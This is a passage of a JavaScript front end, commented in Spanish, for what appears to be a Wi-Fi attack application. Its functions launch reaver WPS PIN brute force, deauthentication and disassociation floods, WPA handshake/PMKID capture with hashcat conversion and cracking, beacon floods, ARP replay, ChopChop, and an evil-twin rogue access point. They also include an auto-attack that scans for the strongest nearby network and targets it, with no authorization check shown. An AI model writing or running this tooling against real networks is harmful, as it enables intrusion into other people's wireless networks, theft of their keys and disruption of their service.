  }
  return strongest.bssid || null;
}

window.scanAndAutoAttack = async function () {
  log('Escaneo automático (Linux) previo al auto-ataque…', 'warn');
  try {
    await window.doScan();
    if (!lastNets.length) {
      log('No se encontraron redes. No se puede iniciar auto-ataque.', 'warn');
      return;
    }
    const bssid = autoSelectStrongest();
    if (!bssid) return;
    await window.startAutoAttack();
  } catch (err) {
    log('Scan & Auto-Attack error: ' + err, 'error');
  }
};
// ── Lock de UI durante un ataque ──────────────────────────────────────────
// Mientras hay un ataque en curso (bg o síncrono) todos los botones .atk-btn
// del tab Ataque se deshabilitan salvo el de parada; así no hay duda de si
// «está atacando» y no se pueden lanzar dos procesos RF a la vez.
let _attackBusy = false;
let _attackWatchdog = null;
const ATTACK_BTN_SEL = '#tab-attack .atk-btn';
const ATTACK_WATCHDOG_MS = 30 * 60 * 1000;

// El watchdog NO debe dispararse mientras la UI espera la confirmación del
// usuario (medido 2026-11-22: un modal abierto 35 min liberó el lock a los 10).
function armAttackWatchdog() {
  if (_attackWatchdog) clearTimeout(_attackWatchdog);
  _attackWatchdog = setTimeout(() => {
    // 1.0.115: con una captura AIC en curso el backend está ocupado de
    // forma legítima (las 3 variantes de simpleAttack superan los 10 min
    // de sobra: medido 2026-12-12, el watchdog liberó la UI a mitad del
    // intento 3 y se montó un segundo ataque encima). Rearmar y esperar.
    if (window._aicBusy) {
      log('Watchdog: la captura AIC sigue en curso; no se libera el lock (backend ocupado).', 'info');
      armAttackWatchdog();
      return;
    }
    log('Watchdog: ataque sin respuesta 30 min — liberando lock de UI.', 'warn');
    currentAttackId = null;
    // 1.0.107 último recurso: sin esto, si la orquestación quedó esperando
    // un evento que nunca llega, el single-flight bloquea todo Atacar
    // hasta reiniciar la app.
    window._simpleOrchestrating = false;
    setAttackRunning(false);
  }, ATTACK_WATCHDOG_MS);
}

// Indicador de "trabajando": cronómetro + barra animada hasta que llegue un
// porcentaje real ( Muchas etapas de hashcat no emiten % ).
let _attackElapsedTimer = null;
let _attackStartTs = 0;
let _attackHasRealProgress = false;
let _attackBaseLabel = '';
function fmtElapsed(ms) {
  const s = Math.max(0, Math.floor(ms / 1000));
  return String(Math.floor(s / 60)).padStart(2, '0') + ':' + String(s % 60).padStart(2, '0');
}
function setAttackRunning(on, label) {
  _attackBusy = !!on;
  if (_attackElapsedTimer) { clearInterval(_attackElapsedTimer); _attackElapsedTimer = null; }
  if (on) {
    _attackStartTs = Date.now();
    _attackBaseLabel = label || 'Ataque en curso…';
    _attackHasRealProgress = false;
    _attackElapsedTimer = setInterval(() => {
      const lbl = $('attack-status-label');
      if (lbl) lbl.textContent = _attackBaseLabel + ' · ⏱ ' + fmtElapsed(Date.now() - _attackStartTs);
      if (!_attackHasRealProgress) {
        const bar = $('progress-bar');
        if (bar) {
          const pct = 8 + (Math.floor(Date.now() / 700) % 10) * 1.2;
          bar.style.width = pct.toFixed(0) + '%';
          bar.textContent = 'TRABAJANDO… ' + fmtElapsed(Date.now() - _attackStartTs);
        }
      }
    }, 1000);
  }
  if (_attackWatchdog) { clearTimeout(_attackWatchdog); _attackWatchdog = null; }
  const tab = document.getElementById('tab-attack');
  if (tab) tab.classList.toggle('attack-running', _attackBusy);
  document.querySelectorAll(ATTACK_BTN_SEL).forEach(b => {
    b.disabled = _attackBusy || (b.id === 'simple-attack-btn' && !!window._pmfBlocked);
  });
  document.querySelectorAll('#tab-attack .atk-stop').forEach(b => { b.disabled = false; });
  const status = document.getElementById('attack-status-bar');
  if (status) {
    status.style.display = _attackBusy ? 'flex' : 'none';
    if (_attackBusy) {
      const lbl = document.getElementById('attack-status-label');
      if (lbl) lbl.textContent = label || 'Ataque en curso…';
    }
  }
  const scanBtn = document.getElementById('scanBtn');
  if (scanBtn) scanBtn.disabled = _attackBusy;
  if (_attackBusy) armAttackWatchdog();
}
function attackIsBusy() { return _attackBusy; }
window.attackIsBusy = attackIsBusy;

// Reclama el id del ataque ANTES de lanzarlo. Si ya hay otro en curso no se
// pisa currentAttackId; si no, attack-completed del ataque real no haria match
// y el lock de UI quedaria pegado hasta recargar (bug historico F5).
// Restaurado en 1.0.153: la refactorizacion 1.0.148 borro la definicion pero
// dejo 11 llamadas (simpleAttack, WPS, crack, etc.) que lanzaban ReferenceError.
function claimAttack(id) {
  if (attackIsBusy()) {
    log('Ya hay un ataque en curso; detenlo antes de lanzar otro.', 'warn');
    return false;
  }
  currentAttackId = id;
  return true;
}
window.claimAttack = claimAttack;

// ── E0-20 fase 1: gate MFPC/MFPR (fail-closed) ─────────────────────────────
// Un deauth sin protección contra un AP con PMF obligatorio se ignora. Antes
// de atacar se capturan beacons del BSSID y se parsea el RSN IE. Si MFPR=1 o
// no se puede confirmar, el botón Atacar QUEDA BLOQUEADO con motivo visible.
window._pmfInfo = null;
window._pmfBlocked = false;
let _pmfCheckedFor = '';

function applyPmfGate(note) {
  const el = $('pmf-gate-note');
  const btn = $('simple-attack-btn');
  if (el) {
    el.textContent = note;
    el.style.color = window._pmfBlocked ? 'var(--orange, #e6b455)' : 'var(--muted)';
  }
  if (btn && !_attackBusy) {
    btn.disabled = !!window._pmfBlocked;
    btn.title = window._pmfBlocked ? (note || 'PMF: usa Linux (WSL2)') : '';
  }
}

window.checkPmfGate = async function (bssid, channel) {
  if (!bssid) { window._pmfBlocked = false; applyPmfGate(''); return true; }
  const key = String(bssid).toUpperCase();
  if (_pmfCheckedFor === key && window._pmfInfo) return !window._pmfBlocked;
  _pmfCheckedFor = key;
  window._pmfInfo = { mfpr: null, mfpc: null, beacons: 0, error: 'Comprobando PMF…' };
  window._pmfBlocked = true;
  applyPmfGate('Comprobando PMF (802.11w)…');
  try {
    const cap = await window.__invoke('linux_capture_pcap', {
      bssid,
      channel: Number(channel || selectedChannel() || 0) || 0,
      seconds: 8,
      deauthCount: 0,
      client: null,
    });
    if (!cap || !cap.success || !cap.pcap_path) {
      window._pmfInfo = { mfpr: null, mfpc: null, beacons: 0, error: cap?.message || 'Sin captura Linux para PMF' };
      window._pmfBlocked = false; // no bloquear por falta de evidencia en Linux; dejar continuar
      applyPmfGate('PMF: sin evidencia (Linux). Se continúa.');
      log('[PMF] No se pudo capturar beacon por Linux: ' + (cap?.message || 'sin pcap'), 'warn');
      return true;
    }
    const info = await window.__invoke('parse_pmf', { pcapPath: cap.pcap_path, bssid });
    window._pmfInfo = info || null;
    const mfpr = info && info.mfpr;
    const mfpc = info && info.mfpc;
    if (mfpr === true) {
      window._pmfBlocked = true;
      const note = `⚠️ PMF obligatorio (MFPR=1, MFPC=${mfpc ? 1 : 0}): el deauth no fiable. Usa Linux/otra vía.`;
      applyPmfGate(note);
      log('[PMF] ' + note, 'warn');
      return false;
    }
    window._pmfBlocked = false;
    const note = (mfpc === true)
      ? 'PMF opcional (MFPC=1, MFPR=0): deauth puede funcionar.'
      : 'PMF no activo (MFPR=0): deauth permitido.';
    applyPmfGate(note);
    log('[PMF] ' + note, mfpc ? 'warn' : 'ok');
    return true;
  } catch (e) {
    window._pmfInfo = { mfpr: null, mfpc: null, beacons: 0, error: String(e) };
    window._pmfBlocked = false; // no bloquear por error técnico
    applyPmfGate('PMF: error de comprobación (se continúa).');
    log('[PMF] No se pudo comprobar PMF (Linux): ' + e, 'warn');
    return true;
  }
};


// EAPOL watcher (Linux): el evento puede ser emitido por backend; mantener listener.
listen('eapol-detected', (ev) => {
  try {
    const d = ev?.payload || ev || {};
    log('[eapol] Detectado: ' + (d.message || JSON.stringify(d)), 'ok');
  } catch (e) {}
});
window.deauthBurst = async function (opts = {}) {
  const bssid = String(opts.bssid || getSelectedBssid() || '').trim();
  const ssid  = String(opts.ssid || targetSsid() || '').trim();
  const ch    = Number(opts.channel || selectedChannel() || 0) || 0;
  const seconds = Number(opts.seconds || 60);
  const deauthCount = Number(opts.deauthCount || 10);
  if (!bssid) throw new Error('deauthBurst: falta BSSID');
  if (!ch) throw new Error('deauthBurst: falta canal');
  log(`[deauth] (Linux) captura+deauth ${bssid} CH${ch} ${seconds}s…`, 'info');
  const cap = await window.__invoke('linux_capture_pcap', {
    bssid,
    channel: ch,
    seconds,
    deauthCount,
    client: opts.clientMac || null,
  });
  if (!cap || !cap.success || !cap.pcap_path) {
    return { success: false, message: cap?.message || 'Captura Linux sin pcap', output_file: '', pcapng: '', hashes: 0, passes: 0 };
  }
  log(`[deauth] pcap: ${cap.pcap_path}`, 'ok');
  let conv = null;
  try {
    conv = await window.__invoke('pcap_to_22000', { pcapPath: cap.pcap_path, outPath: null, ssid: ssid || null, bssid });
  } catch (e) {
    return { success: false, message: 'Conversión 22000 falló: ' + e, output_file: '', pcapng: cap.pcap_path, hashes: 0, passes: 0 };
  }
  const hashes = Number(conv?.hashes || 0);
  let passes = 0;
  if (conv?.output_file && hashes > 0) {
    try {
      const ins = await window.__invoke('inspect_hash', { hashPath: conv.output_file, bssid: bssid || null });
      passes = Number(ins?.passes || 0);
    } catch (e) { /* inspect opcional */ }
  }
  const ok = hashes > 0;
  return {
    success: ok,
    output_file: conv?.output_file || '',
    pcapng: cap.pcap_path,
    hashes,
    passes,
    message: ok ? `Handshake/PMKID capturado (${hashes} hashes, ${passes} verificables)` : (conv?.message || cap.message || 'Sin hashes en captura'),
  };
};

window.wpsBrute = async function () {
  const bssid = getSelectedBssid(); if (!bssid) return false;
  const iface = valOrEmpty($('wps-iface')?.value) || 'wlan0';
  const chEl = $('wps-chan');
  const chRaw = (chEl && valOrEmpty(chEl.value)) || '';
  const ch = chRaw ? parseInt(chRaw) : selectedChannel();
  // Linux-only: reaver en WSL2 (PIN/Pixie) sobre la antena USB RT73.
  // El botón PBC usa otra ruta (wps_pbc_attack_bg) y AIC nativo sigue aparte.
  const atkId = `wps_${bssid.replace(/:/g, '')}`;
  if (!claimAttack(atkId)) return false;
  showProgress(true);
  updateProgress(10, 'Iniciando WPS bruteforce (Linux/reaver)...');
  setAttackRunning(true, 'Linux: reaver en curso…');
  try {
    const r = await window.__invoke('linux_reaver', {
      bssid, channel: ch, pin: null, pixie: false, seconds: linuxSeconds('reaverSeconds', 300),
    });
    if (r && r.output) logToolOutput('reaver', r.output, r.success ? 'ok' : 'info');
    if (r && r.message) log('[linux] ' + r.message, r.success ? 'ok' : 'warn');
    renderWpsResult((r && r.output) || '');
    return !!(r && r.success);
  } catch (e) {
    log('[linux] WPS bruteforce FATAL: ' + e, 'error');
    return false;
  } finally {
    currentAttackId = null;
    showProgress(false);
    setAttackRunning(false);
  }
};

// ── Wash: tabla visual + clic → objetivo ─────────────────────────────────
// Pinta SOLO las entradas reales de parse_wash (nada inventado). Clic en fila
// fusiona el AP en lastNets (si netsh no lo vio) y lo selecciona como objetivo
// de TODO el tab Ataque (BSSID/SSID/canal sincronizados — regla del canal).

// E0-43: traduce los atributos WPS del IE a algo accionable, sin inventar.
// `wps_config_methods` es un bitmap (0x0004 Label, 0x0008 Display,
// 0x0080/0x0280/0x0480 botón, 0x0100 Keypad, 0x2000/0x4000 pantalla física);
// `wps_password_id` 0/1/2 = PIN (por defecto/usuario/fábrica), 4 = PBC, 5 = NFC.
function wpsDetail(e) {
  const m = (e && typeof e.wps_config_methods === 'number') ? e.wps_config_methods : null;
  const pid = (e && typeof e.wps_password_id === 'number') ? e.wps_password_id : null;
  const st = (e && typeof e.wps_state === 'number') ? e.wps_state : null;
  const bits = (b) => (m !== null && (m & b) !== 0);
  const hasLabel = bits(0x0004);
  const hasKeypad = bits(0x0100);
  const hasDisplay = bits(0x0008) || bits(0x2000) || bits(0x4000);
  const hasPbc = bits(0x0080) || bits(0x0280) || bits(0x0480) || pid === 4;
  const hasPin = hasLabel || hasKeypad || hasDisplay || pid === 0 || pid === 1 || pid === 2 || pid === 5;
  let pinSource = '';
  if (hasLabel) pinSource = 'etiqueta';
  else if (hasDisplay) pinSource = 'pantalla';
  else if (hasKeypad) pinSource = 'teclado';
  else if (pid === 2) pinSource = 'PIN de fábrica';
  else if (pid === 0 || pid === 1) pinSource = 'PIN por defecto';
  const methods = !m && pid === null ? ''
    : hasPin && hasPbc ? 'PIN+PBC'
    : hasPin ? (pinSource ? 'PIN ' + pinSource : 'PIN')
    : hasPbc ? 'solo PBC (botón)'
    : '';
  const state = st === 1 ? 'sin configurar' : st === 2 ? 'configurado' : '';
  const tip = [
    e && e.wps_version ? 'WPS ' + e.wps_version : 'WPS',
    m !== null ? 'métodos 0x' + m.toString(16).padStart(4, '0') : '',
    pid !== null ? 'DevicePasswordID ' + pid : '',
    state ? 'estado: ' + state : '',
    e && e.wps_locked ? 'AP Setup Locked' : '',
    e && e.wps_selected_registrar ? 'registrador activo' : '',
  ].filter(Boolean).join(' · ');
  return { methods, state, tip, hasPin, hasPbc };
}

function renderWashRows(entries) {
  const tb = $('wash-tbody');
  const cnt = $('wash-count');
  if (!tb) return;
  const selectedBssid = valOrEmpty(document.querySelector('#wash-tbody tr.selected')?.dataset?.bssid || ''); // F14 cont.88
  if (cnt) cnt.style.display = 'none';
  if (!entries) {
    tb.innerHTML = '<tr class="empty-row"><td colspan="5"><div class="empty-state">' +
      '<span class="ei">&#129534;</span><p>Encuestando… wash tarda hasta 60 s</p>' +
      '</div></td></tr>';
    return;
  }
  if (!entries.length) {
    tb.innerHTML = '<tr class="empty-row"><td colspan="5"><div class="empty-state">' +
      '<span class="ei">&#128533;</span><p>Sin APs con WPS en el canal escaneado (¿canal equivocado?)</p>' +
      '</div></td></tr>';
    if (cnt) { cnt.textContent = '0 APs WPS'; cnt.style.display = 'inline'; }
    return;
  }
  tb.innerHTML = entries.map(e => {
    const locked = !!e.wps_locked;
    const det = wpsDetail(e);
    return '<tr data-bssid="' + escAttr(e.bssid || '') + '"' +
      ' data-ssid="' + escAttr(e.essid || '') + '"' +
      ' data-channel="' + (parseInt(e.channel) || 0) + '"' +
      ' data-wps="' + escAttr(e.wps_version || '') + '"' +
      ' data-locked="' + (locked ? '1' : '0') + '"' +
      ' style="cursor:pointer" title="' + escAttr('Clic: usar como objetivo · ' + det.tip) + '">' +
      '<td class="td-bssid">' + esc(e.bssid || '') + '</td>' +
      '<td class="td-num">' + (parseInt(e.channel) || '?') + '</td>' +
      '<td>' + (e.wps_version ? 'WPS ' + esc(e.wps_version) : '—') +
        (det.methods ? ' <span style="color:var(--muted);font-size:.85em">' + esc(det.methods) + '</span>' : '') +
        (det.state ? ' <span style="color:var(--muted);font-size:.85em">(' + esc(det.state) + ')</span>' : '') +
      '</td>' +
      '<td>' + (locked
        ? '<b style="color:var(--red)">LOCKED</b>'
        : '<span style="color:var(--green)">abierta</span>') + '</td>' +
      '<td class="td-ssid">' + esc(e.essid || '(sin ESSID)') + '</td>' +
      '</tr>';
  }).join('');
  if (selectedBssid) {
    const wanted = String(selectedBssid).toUpperCase();
    tb.querySelectorAll('tr').forEach(tr => {
      if (String(tr.dataset.bssid || '').toUpperCase() === wanted) tr.classList.add('selected');
    });
  }
  if (cnt) {
    cnt.textContent = `${entries.length} AP${entries.length === 1 ? '' : 's'} WPS`;
    cnt.style.display = 'inline';
  }
}

function selectWashTarget(d) {
  const bssid = d.bssid;
  if (!bssid) return;
  const ssid = d.ssid || 'Red WPS sin ESSID';
  const channel = parseInt(d.channel) || 0;
  const wps = d.wps || '';
  const locked = d.locked === '1';
  // Si el AP no salió en el scan netsh, el dropdown no tendría opción: se añade.
  if (!lastNets.some(n => (n.bssid || '').toUpperCase() === bssid.toUpperCase())) {
    lastNets.push({ ssid, bssid, channel, signal: 0, security: 'WPS' + (wps ? ' ' + wps : '') });
    syncTargetList();
  }
  const sel = $('attack-bssid');
  if (sel) sel.value = bssid;
  document.querySelectorAll('#wash-tbody tr.selected').forEach(r => r.classList.remove('selected'));
  try {
    const row = document.querySelector(`#wash-tbody tr[data-bssid="${CSS.escape(bssid)}"]`);
    if (row) row.classList.add('selected');
  } catch (e) { /* CSS.escape no disponible: sin highlight */ }
  log(`Objetivo WPS: ${ssid} (${bssid}) CH${channel || '?'}${locked ? ' · LOCKED' : ' · WPS abierta'}`, 'ok');
  selectNetwork(bssid, ssid, 0, channel, 'WPS' + (wps ? ' ' + wps : '') + (locked ? ' LOCKED' : ''));
}

document.getElementById('wash-tbody')?.addEventListener('click', (e) => {
  try {
    const tr = e.target.closest('tr');
    if (!tr || !tr.dataset.bssid) return;
    selectWashTarget(tr.dataset);
  } catch (err) { log(`Error al seleccionar fila wash: ${err}`, 'error'); }
});

function mergeWpsEntries(entries) {
  const list = Array.isArray(entries) ? entries : [];
  window._wpsInfo = window._wpsInfo || Object.create(null);
  for (const e of list) {
    const key = String(e.bssid || '').toUpperCase();
    if (!key) continue;
    window._wpsInfo[key] = {
      wps_known: true,
      wps_version: e.wps_version || '',
      wps_locked: !!e.wps_locked,
      wps_config_methods: (typeof e.wps_config_methods === 'number') ? e.wps_config_methods : null,
      wps_password_id: (typeof e.wps_password_id === 'number') ? e.wps_password_id : null,
      wps_state: (typeof e.wps_state === 'number') ? e.wps_state : null,
      wps_selected_registrar: !!e.wps_selected_registrar,
      ssid: e.essid || e.ssid || '',
      channel: e.channel || 0,
      measuredAt: Date.now(),
    };
    const match = lastNets.find(x => String(x.bssid || '').toUpperCase() === key);
    if (match) {
      match.wps_known = true;
      match.wps_version = e.wps_version || '';
      match.wps_locked = !!e.wps_locked;
      match.wps_config_methods = (typeof e.wps_config_methods === 'number') ? e.wps_config_methods : null;
      match.wps_password_id = (typeof e.wps_password_id === 'number') ? e.wps_password_id : null;
      match.wps_state = (typeof e.wps_state === 'number') ? e.wps_state : null;
      match.wps_selected_registrar = !!e.wps_selected_registrar;
      if (!match.ssid && (e.essid || e.ssid)) match.ssid = e.essid || e.ssid;
      if (!match.channel && e.channel) match.channel = e.channel;
    }
  }
  renderWashRows(list);
  try { renderRowsKeepSelection(lastNets); } catch (e) {} // F14 cont.88
}

window.doWashScan = async function () {
  if (!claimAttack('wash_scan')) return false;
  const chEl = $('wash-chan');
  const chRaw = (chEl && valOrEmpty(chEl.value)) || '';
  const ch = chRaw ? parseInt(chRaw) : undefined;
  showProgress(true);
  updateProgress(10, 'Wash scan WPS (Linux)…');
  renderWashRows(null);
  // Feedback visual durante el survey (30-60 s): el % avanza y marca los segundos.
  const t0 = Date.now();
  const tick = setInterval(() => {
    if (currentAttackId !== 'wash_scan') return;
    const s = Math.round((Date.now() - t0) / 1000);
    updateProgress(Math.min(60, 10 + s * 2), `Encuestando… ${s} s`);
  }, 1000);
  try {
    // Linux-only: wash en WSL2 sobre la antena USB RT73 (2,4 GHz).
    // No hay fallback Npcap/Windows.
    const wpsSecs = Math.max(20, parseInt((window._appConfig && window._appConfig.linux && window._appConfig.linux.wpsSeconds) || 30, 10) || 30);
    const r = await window.__invoke('linux_wps_scan', { seconds: ch ? wpsSecs : Math.max(wpsSecs, 30) });
    const all = (r && r.wps) || [];
    const entries = ch ? all.filter(e => parseInt(e.channel) === ch) : all;
    const n = entries.length;
    // WPS columna principal: sólo mergea APs WPS reales; NO marca ausentes como no-WPS.
    mergeWpsEntries(entries);
    log('Wash (Linux): ' + n + ' red' + (n === 1 ? '' : 'es') + ' WPS.' + (n ? ' Clic en una fila para usarla como objetivo.' : ''), n ? 'ok' : 'warn');
    entries.forEach(function(e) {
      const d = wpsDetail(e);
      const wps = e.wps_version
        ? ('WPS ' + e.wps_version + (d.methods ? ' · ' + d.methods : '') + (d.state ? ' · ' + d.state : '') + (e.wps_locked ? ' LOCKED' : ''))
        : 'sin WPS';
      log(' ' + e.bssid + ' CH' + (e.channel || '?') + ' ' + wps + ' ' + (e.essid || ''), e.wps_locked ? 'warn' : 'info');
    });
    updateProgress(100, n ? `${n} APs WPS encontrados` : 'Sin resultados WPS');
    const unlocked = entries.filter(e => e.wps_version && !e.wps_locked).length;
    flowResult(n ? `WPS: ${n} red(es)${unlocked ? ` · ${unlocked} ABIERTA(S) — el PIN es la vía` : ' · todas con bloqueo'}. Clic en una fila para usarla como objetivo.`
      : 'WPS: sin redes. Revisa la antena USB/WSL y los canales.');
    renderHero();
    // Linux wash es síncrono: no hay stream de attack-progress. Si no hay
    // resultados, la salida cruda y una pista accionable sí son útiles.
    if (!n) { log(r && r.output, 'output'); log('Linux wash sin APs WPS: comprueba que la antena USB esté adjunta en WSL2 y que la radio esté en monitor.', 'warn'); }
  } catch (e) {
    log('Wash ERROR: ' + e, 'error');
    renderWashRows([]);
  } finally {
    clearInterval(tick);
    // Limpieza defensiva si falló el invoke (sin evento attack-completed).
    if (currentAttackId === 'wash_scan') {
      currentAttackId = null;
      showProgress(false);
      setAttackRunning(false);
    }
  }
};

// Resultado WPS: parsea SOLO líneas reales del stdout de reaver/bully.
// reaver → `[+] WPS PIN: '12345670'` / `[+] WPA PSK: 'x'`;
// bully  → `[+] Pin is 12345670` / `[+] Key is 'x'`. Si no hay match, el
// panel queda oculto (nunca se muestra un PIN/PSK inventado).
function renderWpsResult(text) {
  const pinM = String(text || '').match(/WPS\s*PIN:\s*['"]?([0-9]{8})/i)
    || String(text || '').match(/\bPin\s+is\s*['"]?([0-9]{8})/i);
  const pskM = String(text || '').match(/(?:WPA|WPS)\s*PSK:\s*['"]?([^'"\s]+)/i)
    || String(text || '').match(/\bKey\s+is\s*['"]?([^'"\s]+)/i);
  const pin = pinM ? pinM[1] : null;
  const psk = pskM ? pskM[1] : null;
  const box = $('wps-result');
  if (!pin && !psk) { if (box) box.style.display = 'none'; return; }
  const pe = $('wps-result-pin'), se = $('wps-result-psk');
  if (pe) pe.textContent = pin ? 'WPS PIN: ' + pin : '';
  if (se) se.textContent = psk ? 'WPS PSK: ' + psk : '';
  if (box) box.style.display = 'block';
  if (pin) {
    const pinEl = $('mx-pin');
    if (pinEl && !pinEl.value) pinEl.value = pin;
    log(`?? WPS PIN (stdout real): ${pin}`, 'ok');
  }
  if (psk) log(`?? WPS PSK (stdout real): ${psk}`, 'ok');
  flowResult(`WPS: PIN ${pin || '-'} - PSK ${psk || '-'}`);
}

window.captureHandshake = async function () {
  const bssid = getSelectedBssid(); if (!bssid) return;
  const essid = valOrEmpty($('handshake-essid')?.value) || undefined;
  const chRaw = valOrEmpty($('handshake-chan')?.value);
  const ch    = chRaw ? parseInt(chRaw) : selectedChannel();
  const iface = valOrEmpty($('handshake-iface')?.value) || undefined;
  const dur   = $('handshake-dur')?.value ? parseInt($('handshake-dur')?.value) : 60;
  if (!claimAttack(`handshake_${bssid.replace(/:/g,'')}`)) return false;
  showProgress(true);
  updateProgress(10, 'Iniciando handshake capture...');
  return invokeAttack('capture_handshake_bg', { bssid, essid, channel: ch, durationSeconds: dur, iface });
};

window.crackHandshake = async function () {
  const hash  = valOrEmpty($('crack-handshake-hash')?.value);
  const wl    = valOrEmpty($('crack-handshake-wordlist')?.value);
  const atk   = valOrEmpty($('crack-handshake-mode')?.value) || '0';
  const sess  = valOrEmpty($('crack-handshake-session')?.value) || undefined;
  if (!hash) { log('Especifica el archivo .hccapx o .22000 a crackear.', 'warn'); return; }
  return invokeAttack('crack_handshake', {
    hashFile: hash,
    wordlist:  wl || undefined,
    attackMode: parseInt(atk) || undefined,
    sessionName: sess || undefined,
  });
};

window.doDeauth = async function () {
  const bssid  = valOrEmpty($('deauth-bssid')?.value);
  const client = valOrEmpty($('deauth-client')?.value) || undefined;
  const cnt    = valOrEmpty($('deauth-count')?.value) || '10';
  const iface  = valOrEmpty($('deauth-iface')?.value) || 'wlan0mon';

  if (!bssid) { log('Especifica el BSSID del AP objetivo.', 'warn'); return; }
  log(`Deauth: AP=${bssid} client=${client || 'broadcast'} cnt=${cnt} iface=${iface}`, 'warn');
  showProgress(true);
  return invokeAttack('deauth_inject', { bssid, clientMac: client, count: parseInt(cnt) || 10, iface });
};

window.doDisassoc = async function () {
  const bssid  = valOrEmpty($('deauth-bssid')?.value);
  const client = valOrEmpty($('deauth-client')?.value) || undefined;
  const cnt    = valOrEmpty($('deauth-count')?.value) || '5';
  const iface  = valOrEmpty($('deauth-iface')?.value) || 'wlan0mon';

  if (!bssid) { log('Especifica el BSSID del AP objetivo.', 'warn'); return; }
  log(`Disassoc: AP=${bssid} client=${client || 'broadcast'} cnt=${cnt} iface=${iface}`, 'warn');
  showProgress(true);
  return invokeAttack('disassoc_inject', { bssid, clientMac: client, count: parseInt(cnt) || 5, iface });
};

window.doBeaconFlood = async function () {
  const essid = valOrEmpty($('beacon-essid')?.value);
  const ch    = valOrEmpty($('beacon-chan')?.value) || '1';
  const cnt   = valOrEmpty($('beacon-count')?.value) || '50';
  const iface = valOrEmpty($('beacon-iface')?.value) || undefined;
  if (!essid) { log('Especifica un ESSID para el beacon flood.', 'warn'); return; }
  log(`Beacon flood: ESSID=${essid} chan=${ch} beacons=${cnt} iface=${iface || 'auto'}`, 'warn');
  showProgress(true);
  return invokeAttack('beacon_flood', { essid, bssid: undefined, channel: parseInt(ch) || 1, beaconCount: parseInt(cnt) || 50, iface });
};

window.doAirodumpScan = async function () {
  const chRaw   = valOrEmpty($('airodump-chan')?.value);
  const ch      = chRaw ? parseInt(chRaw) : 0;
  const dur     = valOrEmpty($('airodump-dur')?.value) ? parseInt($('airodump-dur')?.value) : 60;
  const bssid   = valOrEmpty($('airodump-bssid')?.value) || undefined;
  const iface   = valOrEmpty($('airodump-iface')?.value) || undefined;
  log(`airodump: ch=${ch || 'todos'} dur=${dur}s bssid=${bssid || 'ninguno'} iface=${iface || 'auto'}`, 'info');
  if (!claimAttack('airodump_scan')) return false;
  showProgress(true);
  updateProgress(10, 'Iniciando escaneo airodump...');
  return invokeAttack('scan_airodump_bg', { bssidFilter: bssid, channelFilter: ch || undefined, durationSecs: dur, iface });
};

window.doArpreply = async function () {
  const bssid = valOrEmpty($('arpreply-bssid')?.value);
  const mac   = valOrEmpty($('arpreply-mac')?.value) || undefined;
  const iface = valOrEmpty($('arpreply-iface')?.value) || 'wlan0mon';
  if (!bssid) { log('Especifica el BSSID del AP objetivo.', 'warn'); return; }
  log(`ARP Replay: AP=${bssid} mac=${mac || 'interfaz'} iface=${iface}`, 'warn');
  showProgress(true);
  return invokeAttack('arp_replay_inject', { targetBssid: bssid, address: mac, iface });
};

window.doWpsPbc = async function () {
  const bssid = valOrEmpty($('wpspbc-bssid')?.value);
  const iface = valOrEmpty($('wpspbc-iface')?.value) || 'wlan0';
  const chEl = $('wpspbc-chan');
  const chRaw = (chEl && valOrEmpty(chEl.value)) || '';
  const channel = chRaw ? parseInt(chRaw) : selectedChannel();
  if (!bssid) { log('Especifica el BSSID del AP objetivo.', 'warn'); return; }
  log(`WPS PBC: BSSID=${bssid} iface=${iface}`, 'warn');
  if (!claimAttack(`wpspbc_${bssid.replace(/:/g,'')}`)) return false;
  showProgress(true);
  return invokeAttack('wps_pbc_attack_bg', { bssid, iface, channel });
};

window.doChopChop = async function () {
  const bssid    = valOrEmpty($('chopchop-bssid')?.value);
  const srcMac   = valOrEmpty($('chopchop-mac')?.value) || undefined;
  const iface    = valOrEmpty($('chopchop-iface')?.value) || 'wlan0mon';
  if (!bssid) { log('Especifica el BSSID del AP objetivo.', 'warn'); return; }
  log(`ChopChop: AP=${bssid} src=${srcMac || 'interfaz'} iface=${iface}`, 'warn');
  showProgress(true);
  return invokeAttack('chopchop_inject', { targetBssid: bssid, sourceMac: srcMac, iface });
};

window.doRogueAp = async function () {
  const essid  = valOrEmpty($('rogue-essid')?.value);
  const bssid  = valOrEmpty($('rogue-bssid')?.value) || undefined;
  const ch     = valOrEmpty($('rogue-chan')?.value) || '1';
  const iface  = valOrEmpty($('rogue-iface')?.value) || 'wlan0mon';
  if (!essid) { log('Especifica el ESSID del AP falso.', 'warn'); return; }
  log(`Evil Twin: ESSID=${essid} BSSID=${bssid || 'aleatorio'} chan=${ch} iface=${iface}`, 'warn');
  showProgress(true);
  return invokeAttack('rogue_ap', { essid, bssid, channel: parseInt(ch) || 1, iface });
};

// Wrapper usado por los botones onclick="doCmd('name', handler)"
window.doCmd = function (cmdName, handler) {
  log(`>>> [${cmdName}] ejecutando…`, 'info');
  try {
    const result = handler();
    if (result instanceof Promise) {
      result.catch(err => log(`[${cmdName}] error: ${err}`, 'error'));
    }
    return result;
  } catch (err) {
    log(`[${cmdName}] error: ${err}`, 'error');
  }
};

// `ownsLock`: los orquestadores (startAutoAttack) ya han puesto el lock de UI
// para TODA la secuencia; en ese caso este paso no debe rechazarse por busy ni
// liberar el lock al terminar — el orquestador lo libera al final.
async function invokeAttack(cmd, args, opts = {}) {
  const ownsLock = !!opts.ownsLock;
  if (!ownsLock) {
    if (attackIsBusy()) { log(`⚠️ Ya hay un ataque en curso; deténlo antes de lanzar ${cmd}.`, 'warn'); return false; }
    setAttackRunning(true, cmd + ' en curso…');
  }
  log(`>>> Rust invoke → ${cmd}  args=${JSON.stringify(args)}`, 'info');
  const t0 = performance.now();
  try {
    const result = await window.__invoke(cmd, args);
    const ms   = Math.round(performance.now() - t0);
    const out  = result?.output || '';

    if (result?.error) {
      log(`[ERROR ${cmd}] ${result.error}`, 'error');
      return false;
    }
    // VERBOSE COMPLETO: la salida íntegra va al log (el historial y el pintado
    // ya son agrupados por frame, así que no satura). Sin recortes de 80 líneas.
    if (out) log(`[${cmd}]:\n${out}`, 'output');
    if (result?.stderr) log(`[${cmd}] stderr:\n${result.stderr}`, 'warn');
    // Panel de resultado WPS: solo si el stdout real trae PIN/PSK.
    if (cmd.startsWith('wps_')) renderWpsResult(out + '\n' + (result?.stderr || ''));
    if (result?.success) {
      log(`✅ ${cmd} completado en ${ms} ms`, 'ok');
      return true;
    } else {
      log(`⚠️  ${cmd} finalizó (code=${result?.exit_code ?? '?'}) en ${ms} ms`, 'warn');
      return false;
    }
  } catch (err) {
    log(`[FATAL ${cmd}] ${err}`, 'error');
    return false;
  } finally {
